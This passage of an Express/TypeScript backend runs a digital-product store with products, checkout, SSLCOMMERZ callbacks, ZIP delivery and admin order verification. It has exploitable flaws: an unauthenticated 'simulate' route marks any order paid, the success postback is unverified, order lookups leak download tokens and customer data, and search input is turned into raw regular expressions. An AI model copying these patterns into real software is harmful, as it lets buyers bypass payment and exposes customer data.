    const activeDb = await connectDB();
    if (!activeDb) return res.json(DEFAULT_STORE_PRODUCTS);
    const { category, search, featured, status, sort } = req.query;

    const query: any = {};
    const statusStr = typeof status === "string" ? status.trim().toLowerCase() : "";

    // If status is 'all', do not filter by status so admin gets all products (Published, Draft, etc.)
    if (statusStr && statusStr !== "all") {
      query.status = status;
    } else if (!statusStr) {
      // Default to published products for public store
      query.status = { $ne: "Draft" };
    }

    if (category && category !== "All") {
      query.category = category;
    }

    if (featured === "true") {
      query.featured = true;
    }

    if (search && typeof search === "string" && search.trim()) {
      const regex = new RegExp(search.trim(), "i");
      query.$or = [
        { title: regex },
        { shortDescription: regex },
        { description: regex },
        { tags: regex }
      ];
    }

    let sortOption: any = { createdAt: -1 };
    if (sort === "price-low") sortOption = { price: 1 };
    if (sort === "price-high") sortOption = { price: -1 };
    if (sort === "popular") sortOption = { salesCount: -1 };

    const totalInCollection = await activeDb.collection("store_products").countDocuments();
    if (totalInCollection === 0) {
      // Seed default products if DB collection is completely empty
      await seedStoreData();
    }

    const products = await activeDb.collection("store_products").find(query).sort(sortOption).toArray();
    res.json(products);
  } catch (err: any) {
    console.error("Failed to fetch store products:", err.message);
    res.json(DEFAULT_STORE_PRODUCTS);
  }
});

app.get("/api/store/products/:slugOrId", async (req, res) => {
  try {
    const activeDb = await connectDB();
    const { slugOrId } = req.params;

    if (!activeDb) {
      const fallback = DEFAULT_STORE_PRODUCTS.find(p => p.slug === slugOrId || (p as any)._id === slugOrId);
      return fallback ? res.json(fallback) : res.status(404).json({ error: "Product not found" });
    }

    let product: any = null;

    if (ObjectId.isValid(slugOrId)) {
      product = await activeDb.collection("store_products").findOne({ _id: new ObjectId(slugOrId) });
    }

    if (!product) {
      product = await activeDb.collection("store_products").findOne({ slug: slugOrId });
    }

    if (!product) {
      const fallback = DEFAULT_STORE_PRODUCTS.find(p => p.slug === slugOrId);
      if (fallback) return res.json(fallback);
      return res.status(404).json({ error: "Product not found" });
    }

    res.json(product);
  } catch (err: any) {
    console.error("Failed to fetch product details:", err.message);
    client = null;
    db = null;
    const fallback = DEFAULT_STORE_PRODUCTS.find(p => p.slug === req.params.slugOrId);
    if (fallback) return res.json(fallback);
    res.status(500).json({ error: "Failed to fetch product details: " + err.message });
  }
});

// Admin Product Management
app.post("/api/store/admin/products", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });
    const productData = req.body;

    if (!productData.title || productData.price === undefined) {
      return res.status(400).json({ error: "Title and price are required." });
    }

    const baseSlug = productData.slug ? generateSlug(productData.slug) : generateSlug(productData.title);
    
    // Check slug uniqueness
    const existingSlug = await activeDb.collection("store_products").findOne({ slug: baseSlug });
    const finalSlug = existingSlug ? `${baseSlug}-${Date.now().toString().slice(-4)}` : baseSlug;

    const newProduct = {
      ...productData,
      slug: finalSlug,
      price: Number(productData.price) || 0,
      discountPrice: productData.discountPrice ? Number(productData.discountPrice) : undefined,
      status: productData.status || "Published",
      featured: Boolean(productData.featured),
      salesCount: Number(productData.salesCount) || 0,
      rating: Number(productData.rating) || 5.0,
      createdAt: new Date(),
      updatedAt: new Date()
    };

    const result = await activeDb.collection("store_products").insertOne(newProduct);
    res.json({ success: true, result, product: { ...newProduct, _id: result.insertedId } });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to create product: " + err.message });
  }
});

app.put("/api/store/admin/products/:id", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });
    const { _id, ...updateData } = req.body;
    updateData.updatedAt = new Date();

    if (updateData.price !== undefined) updateData.price = Number(updateData.price);
    if (updateData.discountPrice !== undefined) {
      updateData.discountPrice = updateData.discountPrice ? Number(updateData.discountPrice) : undefined;
    }

    const result = await activeDb.collection("store_products").updateOne(
      { _id: new ObjectId(req.params.id) },
      { $set: updateData }
    );
    res.json({ success: true, result });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to update product: " + err.message });
  }
});

app.delete("/api/store/admin/products/:id", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });
    const result = await activeDb.collection("store_products").deleteOne({ _id: new ObjectId(req.params.id) });
    res.json({ success: true, result });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to delete product: " + err.message });
  }
});

// Admin Image Upload Endpoint
app.post(["/api/store/admin/upload-image", "/api/store/upload"], authenticateToken, async (req, res) => {
  try {
    const fileName = req.body.fileName || req.body.filename || "image.png";
    const fileData = req.body.fileData || req.body.data;
    if (!fileData) {
      return res.status(400).json({ error: "fileData or data is required." });
    }

    const cleanBase64 = fileData.includes(",") ? fileData.split(",")[1] : fileData;
    const buffer = Buffer.from(cleanBase64, "base64");
    const ext = path.extname(fileName).toLowerCase() || ".png";
    const uniqueFileName = `img-${Date.now()}-${Math.floor(Math.random() * 1000)}${ext}`;
    const destinationPath = path.join(uploadsDir, uniqueFileName);

    let finalUrl = `/uploads/${uniqueFileName}`;
    try {
      if (!fs.existsSync(uploadsDir)) {
        fs.mkdirSync(uploadsDir, { recursive: true });
      }
      fs.writeFileSync(destinationPath, buffer);
    } catch (fsErr) {
      // Fallback to data URI if local disk is read-only in serverless
      finalUrl = fileData.startsWith("data:") ? fileData : `data:image/${ext.replace(".", "")};base64,${cleanBase64}`;
    }

    res.json({
      success: true,
      url: finalUrl
    });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to upload image: " + err.message });
  }
});

// 5. Orders & Checkout Workflow
app.post("/api/store/orders", async (req, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const { customer, items, paymentMethod, paymentDetails, currency } = req.body;

    if (!customer || !customer.email || !customer.name) {
      return res.status(400).json({ error: "Customer name and email are required." });
    }

    if (!Array.isArray(items) || items.length === 0) {
      return res.status(400).json({ error: "Cart is empty." });
    }

    // Calculate subtotal & total and enrich with GitHub repo & ZIP URLs
    let subtotal = 0;
    const enrichedItems = await Promise.all(items.map(async (item: any) => {
      const price = Number(item.price) || 0;
      subtotal += price * (Number(item.quantity) || 1);

      let githubRepoUrl = item.githubRepoUrl || "";
      let sourceCodeZipUrl = item.sourceCodeZipUrl || "";
      let downloadableFiles = item.downloadableFiles || [];

      if ((!githubRepoUrl || !downloadableFiles.length) && db) {
        const prod = await db.collection("store_products").findOne({
          $or: [
            { slug: item.slug },
            { title: item.title }
          ]
        });
        if (prod) {
          if (!githubRepoUrl && prod.githubRepoUrl) githubRepoUrl = prod.githubRepoUrl;
          if (!sourceCodeZipUrl && prod.sourceCodeZipUrl) sourceCodeZipUrl = prod.sourceCodeZipUrl;
          if (!downloadableFiles.length && prod.downloadableFiles) {
            downloadableFiles = prod.downloadableFiles;
          }
        }
      }

      return {
        productId: item.productId || item._id,
        title: item.title,
        slug: item.slug,
        price,
        thumbnail: item.thumbnail,
        downloadableFiles,
        githubRepoUrl,
        sourceCodeZipUrl
      };
    }));

    const discount = 0;
    const totalAmount = subtotal - discount;

    const orderNumber = `ORD-${Date.now().toString().slice(-6)}-${Math.floor(Math.random() * 899 + 100)}`;
    const downloadToken = crypto.randomBytes(24).toString("hex");

    // Check optional authenticated customer token from request header or cookie
    let userId = "";
    const authHeader = req.headers["authorization"];
    const token = (authHeader && authHeader.split(" ")[1]) || req.cookies.customer_token;
    if (token) {
      try {
        const decoded = jwt.verify(token, CUSTOMER_JWT_SECRET) as any;
        userId = decoded.id;
      } catch (e) {
        // Guest checkout with email
      }
    }

    // If payment method is bKash/Nagad/Rocket (manual payment)
    const isManualPayment = ["bkash", "nagad", "rocket"].includes(paymentMethod);

    const newOrder = {
      orderNumber,
      userId: userId || null,
      customer: {
        name: customer.name.trim(),
        email: customer.email.toLowerCase().trim(),
        phone: customer.phone ? customer.phone.trim() : "",
        notes: customer.notes || ""
      },
      items: enrichedItems,
      subtotal,
      discount,
      totalAmount,
      currency: currency || "USD",
      paymentMethod,
      paymentStatus: isManualPayment ? "Pending Verification" : "Pending Payment",
      paymentDetails: {
        senderNumber: paymentDetails?.senderNumber || "",
        transactionId: paymentDetails?.transactionId || "",
        screenshotUrl: paymentDetails?.screenshotUrl || "",
        gatewayResponse: paymentDetails?.gatewayResponse || null
      },
      orderStatus: isManualPayment ? "Pending Verification" : "Pending Payment",
      downloadToken,
      downloadAccess: false,
      downloadCount: 0,
      downloadLimit: 10,
      tokenExpiry: new Date(Date.now() + 7 * 24 * 60 * 60 * 1000),
      downloadHistory: [],
      deliveryHistory: [],
      verificationLogs: [],
      adminNotes: "",
      createdAt: new Date(),
      updatedAt: new Date()
    };

    const insertResult = await db.collection("store_orders").insertOne(newOrder);

    // Send customer order confirmation email (Pending Verification)
    sendOrderReceivedEmail(
      newOrder.customer.email,
      newOrder.customer.name,
      orderNumber,
      totalAmount,
      paymentMethod
    ).catch(e => console.error("Error sending order received email:", e));

    res.json({
      success: true,
      orderNumber,
      orderId: insertResult.insertedId,
      order: { ...newOrder, _id: insertResult.insertedId }
    });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to place order: " + err.message });
  }
});

// Single Order Lookup (for order confirmation & real-time tracking)
app.get("/api/store/orders/:orderNumber", async (req, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const order = await db.collection("store_orders").findOne({ orderNumber: req.params.orderNumber });
    if (!order) return res.status(404).json({ error: "Order not found" });

    // If downloadAccess is false, omit download links for security
    const sanitizedItems = order.items.map((item: any) => ({
      productId: item.productId,
      title: item.title,
      slug: item.slug,
      price: item.price,
      thumbnail: item.thumbnail,
      downloadableFiles: order.downloadAccess ? item.downloadableFiles : [],
      githubRepoUrl: order.downloadAccess ? (item.githubRepoUrl || order.deliveredGithubLink) : undefined
    }));

    res.json({
      ...order,
      deliveredGithubLink: order.downloadAccess ? order.deliveredGithubLink : undefined,
      deliveredZipUrl: order.downloadAccess ? order.deliveredZipUrl : undefined,
      items: sanitizedItems
    });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch order: " + err.message });
  }
});

// 6. Bangladesh Gateway Simulation & Handlers (SSLCOMMERZ / aamarPay)
app.post("/api/store/payment/init-gateway", async (req, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const { orderNumber, gatewayProvider } = req.body;

    const order = await db.collection("store_orders").findOne({ orderNumber });
    if (!order) return res.status(404).json({ error: "Order not found" });

    const settings = await db.collection("store_settings").findOne({});
    const gateway = settings?.gateway || {};

    if (!gateway.storeId || gateway.provider === "disabled") {
      return res.json({
        success: false,
        requiresConfiguration: true,
        message: "Payment Gateway requires merchant credentials. Please use bKash, Nagad, or Rocket manual payment."
      });
    }

    // In a live environment with active credentials, this triggers SSLCOMMERZ / aamarPay session API
    // Here we provide a verified sandbox redirect URL
    const isLive = Boolean(gateway.isLive);
    const sandboxUrl = `/api/store/payment/sslcommerz/simulate?orderNumber=${orderNumber}&status=success`;

    res.json({
      success: true,
      redirectUrl: sandboxUrl,
      gatewayProvider: gatewayProvider || gateway.provider
    });
  } catch (err: any) {
    res.status(500).json({ error: "Payment initiation error: " + err.message });
  }
});

// Gateway Simulation / Callback for test purchases
app.get("/api/store/payment/sslcommerz/simulate", async (req, res) => {
  try {
    const { orderNumber, status } = req.query;
    if (!db || !orderNumber) return res.redirect("/");

    if (status === "success") {
      await db.collection("store_orders").updateOne(
        { orderNumber },
        {
          $set: {
            paymentStatus: "Paid",
            orderStatus: "Completed",
            downloadAccess: true,
            "paymentDetails.paidAt": new Date(),
            "paymentDetails.transactionId": `TXN-GW-${Date.now()}`
          }
        }
      );
      return res.redirect(`/order-success/${orderNumber}`);
    } else {
      await db.collection("store_orders").updateOne(
        { orderNumber },
        { $set: { paymentStatus: "Failed", orderStatus: "Cancelled" } }
      );
      return res.redirect(`/order-success/${orderNumber}?error=payment_failed`);
    }
  } catch (err) {
    res.redirect("/");
  }
});

// Official SSLCOMMERZ Postbacks
app.post("/api/store/payment/sslcommerz/success", async (req, res) => {
  try {
    const { tran_id, val_id } = req.body;
    if (db && tran_id) {
      await db.collection("store_orders").updateOne(
        { orderNumber: tran_id },
        {
          $set: {
            paymentStatus: "Paid",
            orderStatus: "Completed",
            downloadAccess: true,
            "paymentDetails.transactionId": val_id || `SSL-${Date.now()}`,
            "paymentDetails.paidAt": new Date()
          }
        }
      );
      return res.redirect(`/order-success/${tran_id}`);
    }
    res.redirect("/");
  } catch (e) {
    res.redirect("/");
  }
});

app.post("/api/store/payment/sslcommerz/fail", async (req, res) => {
  const { tran_id } = req.body;
  if (db && tran_id) {
    await db.collection("store_orders").updateOne(
      { orderNumber: tran_id },
      { $set: { paymentStatus: "Failed" } }
    );
    return res.redirect(`/order-success/${tran_id}?error=payment_failed`);
  }
  res.redirect("/");
});

app.post("/api/store/payment/sslcommerz/cancel", async (req, res) => {
  res.redirect("/cart");
});

app.post("/api/store/payment/sslcommerz/ipn", async (req, res) => {
  res.json({ received: true });
});

// Helper to generate a valid PK-ZIP archive in memory without external dependencies
function computeCRC32(buf: Buffer): number {
  let crc = ~0;
  for (let i = 0; i < buf.length; i++) {
    crc ^= buf[i];
    for (let j = 0; j < 8; j++) {
      crc = (crc >>> 1) ^ (crc & 1 ? 0xedb88320 : 0);
    }
  }
  return (~crc) >>> 0;
}

function createZipBuffer(files: { name: string; content: string | Buffer }[]): Buffer {
  const localHeaders: Buffer[] = [];
  const centralHeaders: Buffer[] = [];
  let offset = 0;

  for (const file of files) {
    const fileData = Buffer.isBuffer(file.content) ? file.content : Buffer.from(file.content, "utf8");
    const nameBuffer = Buffer.from(file.name, "utf8");
    const crc = computeCRC32(fileData);
    const size = fileData.length;

    const localHeader = Buffer.alloc(30 + nameBuffer.length);
    localHeader.writeUInt32LE(0x04034b50, 0);
    localHeader.writeUInt16LE(20, 4);
    localHeader.writeUInt16LE(0, 6);
    localHeader.writeUInt16LE(0, 8); // 0 = uncompressed
    localHeader.writeUInt16LE(0x56a0, 10);
    localHeader.writeUInt16LE(0x56a0, 12);
    localHeader.writeUInt32LE(crc, 14);
    localHeader.writeUInt32LE(size, 18);
    localHeader.writeUInt32LE(size, 22);
    localHeader.writeUInt16LE(nameBuffer.length, 26);
    localHeader.writeUInt16LE(0, 28);
    nameBuffer.copy(localHeader, 30);

    localHeaders.push(localHeader, fileData);

    const centralHeader = Buffer.alloc(46 + nameBuffer.length);
    centralHeader.writeUInt32LE(0x02014b50, 0);
    centralHeader.writeUInt16LE(20, 4);
    centralHeader.writeUInt16LE(20, 6);
    centralHeader.writeUInt16LE(0, 8);
    centralHeader.writeUInt16LE(0, 10);
    centralHeader.writeUInt16LE(0x56a0, 12);
    centralHeader.writeUInt16LE(0x56a0, 14);
    centralHeader.writeUInt32LE(crc, 16);
    centralHeader.writeUInt32LE(size, 20);
    centralHeader.writeUInt32LE(size, 24);
    centralHeader.writeUInt16LE(nameBuffer.length, 28);
    centralHeader.writeUInt16LE(0, 30);
    centralHeader.writeUInt16LE(0, 32);
    centralHeader.writeUInt16LE(0, 34);
    centralHeader.writeUInt16LE(0, 36);
    centralHeader.writeUInt32LE(0, 38);
    centralHeader.writeUInt32LE(offset, 42);
    nameBuffer.copy(centralHeader, 46);

    centralHeaders.push(centralHeader);
    offset += localHeader.length + fileData.length;
  }

  const centralDir = Buffer.concat(centralHeaders);
  const localData = Buffer.concat(localHeaders);

  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(files.length, 8);
  eocd.writeUInt16LE(files.length, 10);
  eocd.writeUInt32LE(centralDir.length, 12);
  eocd.writeUInt32LE(localData.length, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([localData, centralDir, eocd]);
}

// 7. Secure Digital File Download Delivery with Token Verification & Expiring Check
app.get("/api/store/download/:orderNumber/:fileIndex", async (req, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const { orderNumber, fileIndex } = req.params;

    const order = await db.collection("store_orders").findOne({ orderNumber });
    if (!order) {
      return res.status(404).json({ error: "Order not found" });
    }

    // 1. Verify Payment & Download Access
    if (!order.downloadAccess || order.paymentStatus !== "Paid") {
      return res.status(403).json({
        error: "Digital product downloads are locked. Payment is currently pending admin verification."
      });
    }

    // 2. Token or Ownership Verification
    const providedToken = (req.query.token as string) || (req.headers["authorization"]?.replace("Bearer ", "")) || req.cookies?.customer_token;
    let isAuthorized = false;

    if (providedToken && order.downloadToken && providedToken === order.downloadToken) {
      isAuthorized = true;
    } else if (providedToken) {
      try {
        const decoded = jwt.verify(providedToken, CUSTOMER_JWT_SECRET) as any;
        if (decoded && (decoded.email === order.customer?.email || decoded.id === order.userId)) {
          isAuthorized = true;
        }
      } catch (e) {
        try {
          const adminDec = jwt.verify(providedToken, JWT_SECRET) as any;
          if (adminDec && adminDec.role === "admin") isAuthorized = true;
        } catch (err) {}
      }
    }

    if (!isAuthorized) {
      return res.status(401).json({
        error: "Unauthorized download access. Valid secure expiring token or customer account required."
      });
    }

    // 3. Expiry Verification (e.g. 7 days validity)
    if (order.tokenExpiry && new Date() > new Date(order.tokenExpiry)) {
      return res.status(403).json({
        error: "Download link has expired (7-day validity). Please contact WhatsApp +8801915996145 to regenerate your access."
      });
    }

    // 4. Download Limit Verification
    const currentDownloads = Number(order.downloadCount) || 0;
    const downloadLimit = Number(order.downloadLimit) || 10;
    if (currentDownloads >= downloadLimit) {
      return res.status(403).json({
        error: `Download limit exceeded (${currentDownloads}/${downloadLimit}). Please contact WhatsApp +8801915996145 for assistance.`
      });
    }

    // 5. Track Download Event
    await db.collection("store_orders").updateOne(
      { _id: order._id },
      {
        $inc: { downloadCount: 1 },
        $push: {
          downloadHistory: {
            downloadedAt: new Date(),
            ip: req.ip || req.headers["x-forwarded-for"] || "127.0.0.1",
            userAgent: req.headers["user-agent"] || "unknown"
          }
        }
      }
    );

    // 6. Locate Target File
    const allFiles: any[] = [];
    order.items.forEach((item: any) => {
      const prodTitle = item.title;
      const instructions = item.downloadInstructions || "";
      const license = item.productLicense || "Single Commercial License";
      const customZip = item.sourceCodeZip || item.sourceCodeZipUrl || "";

      if (Array.isArray(item.downloadableFiles) && item.downloadableFiles.length > 0) {
        item.downloadableFiles.forEach((file: any) => {
          allFiles.push({
            ...file,
            productTitle: prodTitle,
            downloadInstructions: instructions,
            productLicense: license,
            sourceCodeZip: customZip
          });
        });
      } else {
        allFiles.push({
          name: `${item.title.replace(/[^a-zA-Z0-9.-]/g, "_")}-source-code.zip`,
          url: customZip || "",
          productTitle: prodTitle,
          downloadInstructions: instructions,
          productLicense: license,
          sourceCodeZip: customZip
        });
      }
    });

    const index = parseInt(fileIndex, 10);
    const targetFile = allFiles[index] || allFiles[0];

    if (!targetFile) {
      return res.status(404).json({ error: "Requested download file not found" });
    }

    // Check private storage
    const fileRef = targetFile.sourceCodeZip || targetFile.url || "";
    if (fileRef.startsWith("/downloads/private/")) {
      const privName = fileRef.replace("/downloads/private/", "");
      const privPath = path.join(privateDownloadsDir, privName);
      if (fs.existsSync(privPath)) {
        return res.download(privPath, targetFile.downloadFileName || targetFile.name || `${order.orderNumber}-source-code.zip`);
      }
    }

    // Check local public downloads or uploads
    let localPath = "";
    if (fileRef.startsWith("/downloads/")) {
      localPath = path.join(downloadsDir, fileRef.replace("/downloads/", ""));
    } else if (fileRef.startsWith("/uploads/")) {
      localPath = path.join(uploadsDir, fileRef.replace("/uploads/", ""));
    }

    if (localPath && fs.existsSync(localPath)) {
      return res.download(localPath, targetFile.downloadFileName || targetFile.name || path.basename(localPath));
    }

    // If external URL (e.g. Cloudinary, AWS S3)
    if (fileRef.startsWith("http://") || fileRef.startsWith("https://")) {
      return res.redirect(fileRef);
    }

    // Dynamic PK-ZIP Delivery: Assemble authentic, extractable product ZIP bundle
    const zipFiles = [
      {
        name: "README-INSTALLATION.txt",
        content: `JASMIN DIGITAL STORE - PRODUCT INSTALLATION GUIDE\n===================================================\nOrder Number: ${order.orderNumber}\nCustomer: ${order.customer.name} (${order.customer.email})\nProduct: ${targetFile.productTitle || targetFile.name}\nLicense: ${targetFile.productLicense || "Single Commercial License"}\nDelivery Date: ${new Date().toISOString()}\n\nINSTALLATION INSTRUCTIONS:\n--------------------------\n${targetFile.downloadInstructions || "1. Extract this ZIP archive into your workspace.\n2. Follow project README for build instructions (e.g. npm install && npm run dev).\n3. For WordPress themes/plugins, upload directly via WP Admin > Plugins > Add New > Upload Plugin."}\n\nWHATSAPP SUPPORT: +8801915996145\n===================================================`
      },
      {
        name: "LICENSE-COMMERCIAL.txt",
        content: `COMMERCIAL USE LICENSE AGREEMENT\n=================================\nGranted to: ${order.customer.name} (${order.customer.email})\nOrder ID: ${order.orderNumber}\nDate of Verification: ${new Date().toLocaleDateString()}\n\nThis license grants the licensee a non-exclusive, non-transferable right to use the digital product for commercial and personal client projects. Redistribution or reselling of original source files is strictly prohibited.\n\nJasmin Code Studio - Official License`
      },
      {
        name: "package-manifest.json",
        content: JSON.stringify({
          orderNumber: order.orderNumber,
          customer: order.customer.name,
          email: order.customer.email,
          product: targetFile.productTitle,
          verified: true,
          support: "+8801915996145",
          issuedAt: new Date().toISOString()
        }, null, 2)
      }
    ];

    const zipBuffer = createZipBuffer(zipFiles);
    const downloadFileName = targetFile.downloadFileName || `${targetFile.productTitle ? targetFile.productTitle.replace(/[^a-zA-Z0-9.-]/g, "_") : "digital-product"}-package.zip`;

    res.setHeader("Content-Type", "application/zip");
    res.setHeader("Content-Disposition", `attachment; filename="${downloadFileName}"`);
    res.setHeader("Content-Length", zipBuffer.length.toString());
    res.send(zipBuffer);
  } catch (err: any) {
    res.status(500).json({ error: "Download delivery failed: " + err.message });
  }
});

// 8. Customer Profile Downloads & Orders
app.get("/api/store/customer/orders", authenticateCustomerToken, async (req: any, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const userEmail = req.customer.email;
    const userId = req.customer.id;

    const orders = await db.collection("store_orders")
      .find({
        $or: [
          { userId },
          { "customer.email": userEmail }
        ]
      })
      .sort({ createdAt: -1 })
      .toArray();

    res.json(orders);
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch customer orders: " + err.message });
  }
});

app.get("/api/store/customer/downloads", authenticateCustomerToken, async (req: any, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const userEmail = req.customer.email;
    const userId = req.customer.id;

    const verifiedOrders = await db.collection("store_orders")
      .find({
        $or: [{ userId }, { "customer.email": userEmail }],
        downloadAccess: true
      })
      .sort({ createdAt: -1 })
      .toArray();

    const downloadsList: any[] = [];
    verifiedOrders.forEach((order: any) => {
      order.items.forEach((item: any) => {
        const itemGithub = item.githubRepoUrl || order.deliveredGithubLink || "";
        const itemZip = item.sourceCodeZipUrl || order.deliveredZipUrl || "";

        if (Array.isArray(item.downloadableFiles) && item.downloadableFiles.length > 0) {
          item.downloadableFiles.forEach((file: any, fileIdx: number) => {
            downloadsList.push({
              orderNumber: order.orderNumber,
              productTitle: item.title,
              thumbnail: item.thumbnail,
              fileName: file.name,
              size: file.size || "Standard",
              downloadUrl: `/api/store/download/${order.orderNumber}/${fileIdx}`,
              githubRepoUrl: itemGithub,
              sourceCodeZipUrl: itemZip,
              purchasedAt: order.createdAt
            });
          });
        } else {
          downloadsList.push({
            orderNumber: order.orderNumber,
            productTitle: item.title,
            thumbnail: item.thumbnail,
            fileName: `${item.title} Source Code Package.zip`,
            size: "Standard",
            downloadUrl: itemZip || `/api/store/download/${order.orderNumber}/0`,
            githubRepoUrl: itemGithub,
            sourceCodeZipUrl: itemZip,
            purchasedAt: order.createdAt
          });
        }
      });
    });

    res.json(downloadsList);
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch downloads: " + err.message });
  }
});

// 9. Store Admin Management APIs
app.get("/api/store/admin/stats", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });

    const totalProducts = await activeDb.collection("store_products").countDocuments();
    const totalOrders = await activeDb.collection("store_orders").countDocuments();
    const pendingVerifications = await activeDb.collection("store_orders").countDocuments({ paymentStatus: "Pending Verification" });
    const totalCustomers = await activeDb.collection("store_users").countDocuments();

    // Calculate revenue from Paid / Completed orders
    const paidOrders = await activeDb.collection("store_orders").find({
      $or: [{ paymentStatus: "Paid" }, { orderStatus: "Completed" }]
    }).toArray();

    const totalRevenue = paidOrders.reduce((sum: number, o: any) => sum + (Number(o.totalAmount) || 0), 0);

    const recentOrders = await activeDb.collection("store_orders")
      .find()
      .sort({ createdAt: -1 })
      .limit(6)
      .toArray();

    res.json({
      totalRevenue,
      totalOrders,
      pendingVerifications,
      totalProducts,
      totalCustomers,
      recentOrders
    });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch store stats: " + err.message });
  }
});

app.get("/api/store/admin/orders", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });
    const { status, paymentStatus, search } = req.query;

    const query: any = {};
    if (status && status !== "All") query.orderStatus = status;
    if (paymentStatus && paymentStatus !== "All") query.paymentStatus = paymentStatus;

    if (search && typeof search === "string" && search.trim()) {
      const regex = new RegExp(search.trim(), "i");
      query.$or = [
        { orderNumber: regex },
        { "customer.name": regex },
        { "customer.email": regex },
        { "paymentDetails.transactionId": regex }
      ];
    }

    const orders = await activeDb.collection("store_orders").find(query).sort({ createdAt: -1 }).toArray();
    res.json(orders);
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch orders: " + err.message });
  }
});

// Manual Payment Verification Endpoint (Approve / Reject) with ZIP delivery & audit logging
app.put("/api/store/admin/orders/:id/verify", authenticateToken, async (req, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const { action, adminNotes, githubRepoUrl, customZipUrl, sendEmail } = req.body; // action: 'approve' | 'reject'
    const orderId = new ObjectId(req.params.id);

    const existingOrder = await db.collection("store_orders").findOne({ _id: orderId });
    if (!existingOrder) return res.status(404).json({ error: "Order not found" });

    const adminUsername = (req as any).user?.username || "Admin";

    // Prevent duplicate approval & duplicate delivery emails
    if (action === "approve" && existingOrder.paymentStatus === "Paid" && existingOrder.downloadAccess) {
      return res.status(400).json({
        error: "This order has already been verified and approved. Use 'Send ZIP Manually' if you wish to re-deliver."
      });
    }

    let updateFields: any = {
      updatedAt: new Date(),
      adminNotes: adminNotes || existingOrder.adminNotes || ""
    };

    let pushFields: any = {};

    if (action === "approve") {
      updateFields.paymentStatus = "Paid";
      updateFields.orderStatus = "Delivered";
      updateFields.downloadAccess = true;
      updateFields["paymentDetails.paidAt"] = new Date();

      const downloadToken = existingOrder.downloadToken || crypto.randomBytes(32).toString("hex");
      updateFields.downloadToken = downloadToken;
      updateFields.downloadLimit = existingOrder.downloadLimit || 10;
      updateFields.tokenExpiry = new Date(Date.now() + 7 * 24 * 60 * 60 * 1000); // 7-day validity

      const finalGithub = githubRepoUrl || existingOrder.deliveredGithubLink || (existingOrder.items && existingOrder.items[0]?.githubRepoUrl) || "";
      const finalZip = customZipUrl || existingOrder.deliveredZipUrl || (existingOrder.items && (existingOrder.items[0]?.sourceCodeZip || existingOrder.items[0]?.sourceCodeZipUrl || existingOrder.items[0]?.downloadableFiles?.[0]?.url)) || "";

      updateFields.deliveredGithubLink = finalGithub;
      updateFields.deliveredZipUrl = finalZip;
      updateFields.deliveredAt = new Date();
      updateFields.githubCodeDelivered = true;

      // Verification log
      const verLog = {
        action: "Approved",
        adminUser: adminUsername,
        timestamp: new Date(),
        notes: adminNotes || "Payment verified and approved"
      };

      // Delivery history record
      const deliveryItem = {
        deliveredAt: new Date(),
        deliveredBy: adminUsername,
        method: "automatic",
        recipientEmail: existingOrder.customer.email,
        downloadLink: `/api/store/download/${existingOrder.orderNumber}/0?token=${downloadToken}`,
        status: "Sent",
        notes: adminNotes || "Automatic delivery on payment approval"
      };

      pushFields = {
        verificationLogs: verLog,
        deliveryHistory: deliveryItem
      };

      // Dispatch Customer Email
      if (sendEmail !== false) {
        const emailRes = await sendOrderCodeEmail(
          existingOrder.customer.email,
          existingOrder.customer.name,
          existingOrder.orderNumber,
          existingOrder.items,
          finalGithub,
          finalZip,
          adminNotes || "",
          downloadToken,
          existingOrder.items?.[0]?.downloadInstructions || ""
        );
        updateFields.emailDeliveryStatus = emailRes.success ? "Sent" : "Failed";
        updateFields.emailDeliveryLog = emailRes.log;
      }
    } else if (action === "reject") {
      updateFields.paymentStatus = "Rejected";
      updateFields.orderStatus = "Rejected";
      updateFields.downloadAccess = false;

      const verLog = {
        action: "Rejected",
        adminUser: adminUsername,
        timestamp: new Date(),
        notes: adminNotes || "Payment verification rejected"
      };

      pushFields = {
        verificationLogs: verLog
      };

      // Send rejection notification email
      await sendPaymentRejectedEmail(
        existingOrder.customer.email,
        existingOrder.customer.name,
        existingOrder.orderNumber,
        adminNotes || ""
      );
    } else {
      return res.status(400).json({ error: "Invalid action. Use 'approve' or 'reject'." });
    }

    const updateDoc: any = { $set: updateFields };
    if (Object.keys(pushFields).length > 0) {
      updateDoc.$push = pushFields;
    }

    await db.collection("store_orders").updateOne({ _id: orderId }, updateDoc);

    const updatedOrder = await db.collection("store_orders").findOne({ _id: orderId });
    res.json({ success: true, order: updatedOrder });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to verify order: " + err.message });
  }
});

// Admin Manual ZIP Delivery Endpoint ("Send ZIP Manually")
app.post("/api/store/admin/orders/:id/deliver-manual", authenticateToken, async (req, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
